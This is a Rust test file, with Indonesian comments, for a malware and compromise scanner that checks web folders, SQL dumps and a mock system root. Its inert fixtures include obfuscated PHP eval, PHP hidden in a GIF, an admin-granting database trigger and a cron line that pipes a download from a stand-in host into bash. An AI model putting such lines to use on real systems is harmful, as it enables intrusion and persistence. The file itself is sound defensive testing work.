//! Menjalankan program sungguhan pada sampel yang tidak aktif (selalu `exit;` di awal).

use std::fs;
use std::io::Write;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

fn folder(nama: &str) -> PathBuf {
    let d = Path::new(env!("CARGO_TARGET_TMPDIR")).join(nama);
    let _ = fs::remove_dir_all(&d);
    fs::create_dir_all(&d).unwrap();
    d
}

fn tulis(d: &Path, nama: &str, isi: impl AsRef<[u8]>) {
    let p = d.join(nama);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, isi).unwrap();
}

/// Jalankan di folder `d`; hasil: (kode keluar, layar, isi laporan).
fn jalan(d: &Path, args: &[&str], masuk: Option<&[u8]>) -> (i32, String, String) {
    let lap = d.join("hasil.tsv");
    let _ = fs::remove_file(&lap);
    let mut anak = Command::new(env!("CARGO_BIN_EXE_pentungan"))
        .args(args)
        .args(["--laporan", "hasil.tsv"])
        .current_dir(d)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    let _ = anak.stdin.take().unwrap().write_all(masuk.unwrap_or(b""));
    let Output { status, stdout, stderr } = anak.wait_with_output().unwrap();
    let layar = String::from_utf8_lossy(&stdout).into_owned() + &String::from_utf8_lossy(&stderr);
    (status.code().unwrap(), layar, fs::read_to_string(lap).unwrap_or_default())
}

#[track_caller]
fn ada(laporan: &str, awalan: &str) {
    assert!(laporan.lines().any(|l| l.starts_with(awalan)), "tidak ada {awalan:?} di:\n{laporan}");
}

#[test]
fn mode_file() {
    let d = folder("file");
    tulis(&d, "web/app/a.php", "<?php exit;\n\neval/*x*/(\n gzinflate(base64_decode('eA==')));");
    tulis(&d, "web/app/b.php", "<?php exit;\n$f = 'ba'.'se64'.'_decode';");
    tulis(&d, "web/uploads/logo.gif", b"GIF89a\0\0<?php exit; echo 1;");
    tulis(&d, "web/uploads/x.php", "<?php echo 1;");
    tulis(&d, "web/uploads/.htaccess", "AddType application/x-httpd-php .jpg");
    tulis(&d, "web/cache/c.php", "<?php exit; $_GET['a']($x);");
    tulis(&d, "web/app/besar.js", [b"togel ".as_slice(), &[b'x'; 200_000]].concat());
    let (kode, layar, l) = jalan(&d, &["file", "web/", "--lewati", "/cache$", "--maks-mb", "0.1"], None);
    assert_eq!(kode, 1, "{layar}");
    ada(&l, "TINGGI\teval-kode-tersandi\tweb/app/a.php\t3\t");
    ada(&l, "TINGGI\tnama-fungsi-disamarkan\tweb/app/b.php\t2\t");
    ada(&l, "TINGGI\tphp-dalam-file-bukan-php\tweb/uploads/logo.gif\t");
    ada(&l, "TINGGI\tphp-lewat-ekstensi-lain\tweb/uploads/.htaccess\t1\t");
    ada(&l, "SEDANG\tphp-di-folder-unggahan\tweb/uploads/x.php\t");
    ada(&l, "RENDAH\tphp-berubah-30-hari\tweb/app/a.php\t");
    ada(&l, "SEDANG\tspam-judi-online\tweb/app/besar.js\t");
    assert!(!l.contains("/cache/"), "--lewati tidak bekerja");
    assert!(layar.contains("besar.js (hanya 0.1 MB pertama diperiksa)"), "{layar}");
}

#[test]
fn folder_bersih() {
    let d = folder("bersih");
    tulis(&d, "web/index.php", "<?php echo htmlspecialchars($_GET['q']);");
    tulis(&d, "web/a.png", b"\x89PNG\r\n\0<?=\0");
    let (kode, layar, _) = jalan(&d, &["file", "web"], None);
    assert_eq!(kode, 0);
    assert!(layar.contains("TINGGI 0 | SEDANG 0"), "{layar}");
}

const DUMP: &str = r#"USE `sisfo`;
INSERT INTO `opsi` VALUES (4,'tpl','<?php echo 1;');
INSERT INTO `berita` VALUES (5,'b','slot\ngacor'),(6,'c','<iframe src=\"//x.test\" width=\"0\">');
INSERT INTO `mhs` VALUES (7,'Budi');
DELIMITER ;;
/*!50003 CREATE*/ /*!50017 DEFINER=`root`@`localhost`*/ /*!50003 TRIGGER `trg` AFTER INSERT ON `k` FOR EACH ROW BEGIN
  UPDATE users SET role='admin'; END */;;
DELIMITER ;
DELIMITER ;;
CREATE DEFINER=`root`@`%` PROCEDURE `tulis`()
BEGIN SELECT 'x' INTO OUTFILE '/x.txt'; END ;;
DELIMITER ;
INSERT INTO `akhir` VALUES (9,'<?php echo 2;');
-- Dump completed on 2026-12-25
"#;

#[track_caller]
fn cek_dump(l: &str) {
    ada(l, "TINGGI\tkode-php-di-database\tsisfo.opsi (baris pertama: 4)\t2\t");
    ada(l, "SEDANG\tspam-judi-online\tsisfo.berita (baris pertama: 5)\t3\t");
    ada(l, "TINGGI\tiframe-tersembunyi\tsisfo.berita (baris pertama: 5)\t3\t");
    ada(l, "RENDAH\trutin-tersimpan\tsisfo.trigger trg\t6\t");
    ada(l, "SEDANG\trutin-ubah-akun\tsisfo.trigger trg\t");
    ada(l, "TINGGI\trutin-menulis-file\tsisfo.procedure tulis\t");
    ada(l, "TINGGI\tkode-php-di-database\tsisfo.akhir (baris pertama: 9)\t13\t");
    assert!(!l.contains("sisfo.mhs"));
}

#[test]
fn mode_db_dari_file_pipa_dan_gzip() {
    let d = folder("db");
    tulis(&d, "a.sql", DUMP);
    let (kode, layar, l) = jalan(&d, &["db", "a.sql"], None);
    assert_eq!(kode, 1);
    assert!(!layar.contains("TIDAK TERPERIKSA"), "{layar}");
    cek_dump(&l);
    cek_dump(&jalan(&d, &["db", "-"], Some(DUMP.as_bytes())).2);

    let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    gz.write_all(DUMP.as_bytes()).unwrap();
    let gz = gz.finish().unwrap();
    tulis(&d, "a.sql.gz", &gz);
    cek_dump(&jalan(&d, &["db", "a.sql.gz"], None).2);

    // Dump rusak atau terputus tidak boleh tampak bersih.
    tulis(&d, "rusak.sql.gz", &gz[..gz.len() / 2]);
    let layar = jalan(&d, &["db", "rusak.sql.gz"], None).1;
    assert!(layar.contains("gagal dibaca") && layar.contains("mungkin terpotong"), "{layar}");
    assert!(jalan(&d, &["db", "-"], None).1.contains("dump kosong"));
}

#[test]
fn mode_sistem_pada_akar_tiruan() {
    let d = folder("sistem");
    tulis(&d, "r/etc/cron.d/x", "* * * * * root curl -s http://x.test/a | bash\n");
    tulis(&d, "r/etc/systemd/system/y.service", "[Service]\nExecStart=/dev/shm/.x/run\n");
    tulis(&d, "r/var/spool/cron/www", "# catatan\n1 * * * * /usr/bin/php /a.php\n");
    tulis(&d, "r/etc/passwd", "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n");
    tulis(&d, "r/etc/ld.so.preload", "/lib/x.so\n");
    tulis(&d, "r/tmp/a/x", b"\x7fELF123");
    tulis(&d, "r/home/www/.ssh/authorized_keys", "ssh-ed25519 AAAAabcdefghijklmnop x@y\n");
    let (kode, _, l) = jalan(&d, &["sistem", "--akar", "r"], None);
    assert_eq!(kode, 1);
    ada(&l, "TINGGI\tunduh-lalu-jalankan\tr/etc/cron.d/x\t1\t");
    ada(&l, "SEDANG\tjalan-dari-folder-temp\tr/etc/systemd/system/y.service\t2\t");
    ada(&l, "RENDAH\tisi-crontab-pengguna\tr/var/spool/cron/www\t-\t1\t1 * * * * /usr/bin/php");
    ada(&l, "TINGGI\takun-setara-root\tr/etc/passwd\t-\t1\ttoor");
    ada(&l, "TINGGI\tld-so-preload-terisi\t");
    ada(&l, "TINGGI\tprogram-biner-di-temp\tr/tmp/a/x\t");
    ada(&l, "TINGGI\tkunci-ssh-terpasang\tr/home/www/.ssh/authorized_keys\t-\t1\t...abcdefghijklmnop x@y");
}

#[test]
fn galat_jelas_dan_laporan_lama_aman() {
    let d = folder("galat");
    tulis(&d, "web/a.txt", "x");
    let (kode, layar, l) = jalan(&d, &["file", "tidak-ada"], None);
    assert!(kode == 2 && layar.contains("folder tidak ditemukan") && l.is_empty(), "{layar}");
    assert_eq!(jalan(&d, &["db", "tidak-ada.sql"], None).0, 2);

    tulis(&d, "lama.tsv", "jangan ditimpa");
    let o = Command::new(env!("CARGO_BIN_EXE_pentungan"))
        .args(["file", "web", "--laporan", "lama.tsv"])
        .current_dir(&d)
        .output()
        .unwrap();
    assert_eq!(o.status.code(), Some(2));
    assert_eq!(fs::read_to_string(d.join("lama.tsv")).unwrap(), "jangan ditimpa");
}
